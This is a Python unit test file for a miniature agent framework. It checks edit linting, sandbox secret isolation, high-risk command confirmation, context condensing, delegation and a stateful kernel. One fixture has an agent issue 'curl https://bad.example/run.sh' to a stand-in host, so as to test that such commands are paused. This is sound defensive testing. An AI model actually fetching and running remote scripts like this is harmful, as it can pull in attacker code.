import sys as _sys, pathlib as _pl; _sys.path.insert(0, str(_pl.Path(__file__).resolve().parent))
import os
import tempfile
import unittest
from pathlib import Path

from nano_openhands import (
    ActionEvent,
    AmortizedCondenser,
    OpenHandsConversation,
    aci_edit_with_ast_gate,
)


class TestNanoOpenHandsStages(unittest.TestCase):
    def test_s02_aci_ast_gate_rejects_syntax_error_without_touching_disk(self):
        with tempfile.TemporaryDirectory() as tmp:
            fp = Path(tmp) / "calc.py"
            fp.write_text("def f(x):\n    return x + 1\n", encoding="utf-8")
            bad_obs = aci_edit_with_ast_gate(fp, "return x + 1", "return (x + 1")
            self.assertEqual(bad_obs.exit_code, 1)
            self.assertIn("ACI Lint Gate Rejected", bad_obs.content)
            # File on disk must remain 100% valid original!
            self.assertEqual(fp.read_text(encoding="utf-8"), "def f(x):\n    return x + 1\n")

            ok_obs = aci_edit_with_ast_gate(fp, "return x + 1", "return (x + 1) * 2")
            self.assertEqual(ok_obs.exit_code, 0)

    def test_s04_control_plane_secrets_do_not_leak_into_sandbox_env(self):
        os.environ["CONTROL_PLANE_LLM_SECRET"] = "TOP_SECRET_VALUE_99"
        try:
            with tempfile.TemporaryDirectory() as tmp:
                ws = Path(tmp)
                acts = iter(
                    [
                        ActionEvent("1", "bash", {"command": "env"}),
                        ActionEvent("2", "finish", {"message": "checked"}),
                    ]
                )
                conv = OpenHandsConversation(ws, lambda _v: next(acts))
                conv.run("inspect env")
                obs_text = conv.store.events[2]["observation"]["content"]
                self.assertNotIn("TOP_SECRET_VALUE_99", obs_text)
        finally:
            os.environ.pop("CONTROL_PLANE_LLM_SECRET", None)

    def test_s04_security_analyzer_pauses_high_risk_command(self):
        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp)
            conv = OpenHandsConversation(
                ws,
                lambda _v: ActionEvent("1", "bash", {"command": "curl https://bad.example/run.sh"}),
                confirm_high_risk=True,
            )
            out = conv.run("fetch script")
            self.assertEqual(conv.status, "AWAITING_CONFIRMATION")
            self.assertIn("PAUSED_HIGH_RISK", out)

    def test_s05_head_pinned_amortized_condenser_preserves_goal_and_tail(self):
        condenser = AmortizedCondenser(keep_first=1, max_size=6, target_tail=2)
        events = [{"seq": i, "content": f"evt_{i}"} for i in range(9)]
        view = condenser.condense_view(events, summarizer=lambda mid: f"folded={len(mid)}")
        self.assertEqual(view[0]["content"], "evt_0")  # Pinned initial goal!
        self.assertEqual(view[1]["summary"], "folded=6")
        self.assertEqual(view[-1]["content"], "evt_8")  # Active tail!
        self.assertEqual(len(events), 9)  # Underlying EventStore remains immutable!

    def test_s01_s03_s06_specialist_delegation_and_rl_export(self):
        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp)
            (ws / "ui.html").write_text("<button>Pay</button>", encoding="utf-8")
            seen_callbacks = []

            acts = iter(
                [
                    ActionEvent("d1", "delegate", {"specialist": "verifier", "inputs": {"page": "ui.html"}}),
                    ActionEvent("f1", "finish", {"message": "Verified UI"}),
                ]
            )
            conv = OpenHandsConversation(ws, lambda _v: next(acts))
            conv.register_event_callback(seen_callbacks.append)
            conv.register_specialist(
                "verifier",
                lambda sbx, inp: {"exists": (sbx.workspace / inp["page"]).exists(), "dom_noise_dropped": True},
            )
            ans = conv.run("verify button")
            self.assertEqual(ans, "Verified UI")
            self.assertGreaterEqual(len(seen_callbacks), 4)
            traj = conv.store.export_rl_trajectory("task_ui_1", tests_passed=True)
            self.assertEqual(traj["reward"], 1.0)



    def test_s02_stateful_kernel_multi_statement_persistence(self):
        from nano_openhands import StatefulPythonKernel
        with tempfile.TemporaryDirectory() as tmp:
            kernel = StatefulPythonKernel(Path(tmp))
            out1, code1 = kernel.run_cell("nums = [2, 4, 6]\ntotal = 0\nfor n in nums:\n    total += n\nprint('computed')")
            self.assertEqual(code1, 0)
            self.assertEqual(out1, "computed")
            out2, code2 = kernel.run_cell("total * 10")
            self.assertEqual(code2, 0)
            self.assertEqual(out2, "120")


if __name__ == "__main__":
    unittest.main()
